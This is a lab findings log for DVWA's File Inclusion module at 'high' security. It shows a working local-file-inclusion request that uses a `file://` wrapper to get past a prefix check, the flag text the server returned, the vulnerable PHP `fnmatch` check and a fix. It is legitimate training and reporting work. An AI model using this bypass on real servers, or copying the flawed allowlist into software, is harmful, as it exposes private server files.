# Findings Log — DVWA File Inclusion, Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Inclusion
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Wildcard allowlist still permits arbitrary local file reads via file:// wrapper
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/fi/
- Timestamp: 2026-08-18T13:08:27Z
- Description: HIGH only checks that the requested page starts with `file` or equals `include.php`. A `file://` URI pointing at `D:/xampp/htdocs/dvwa/hackable/flags/fi.php` satisfied the prefix test and caused the server to include the target file.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/fi/?page=file://D:/xampp/htdocs/dvwa/hackable/flags/fi.php&proof=fi-high-20260818`
  - Output: response included the hidden quote content.
  - Screenshot: ![File inclusion high result](evidence/fi-high-result.png)
  - Request/Response:

HTTP Request
```http
GET /dvwa/vulnerabilities/fi/?page=file://D:/xampp/htdocs/dvwa/hackable/flags/fi.php&proof=fi-high-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=sejomihjasqlq5te30oee10l58; security=high
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
1.) Bond. James Bond
2.) My name is Sherlock Holmes. It is my business to know what other people don't know.
4.) The pool on the roof must have a leak.
<!-- 5.) The world isn't run by weapons anymore, or energy, or money. It's run by little ones and zeroes, little bits of data. It's all just electrons. -->
```
- Why this exchange proves the finding: a file URI outside the intended lab pages passed validation and was included successfully.
- Impact: Attackers can still reach arbitrary local files and chain this behavior with other bugs.
- Remediation: Replace prefix matching with an exact allowlist of canonical filenames and reject wrappers.
- Vulnerable code:

```php
if( !fnmatch( "file*", $file ) && $file != "include.php" ) {
    echo "ERROR: File not found!";
    exit;
}
```
- Why it is vulnerable: checking only the beginning of the string allows dangerous wrapper URIs such as `file://`.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\fi\source\high.php`
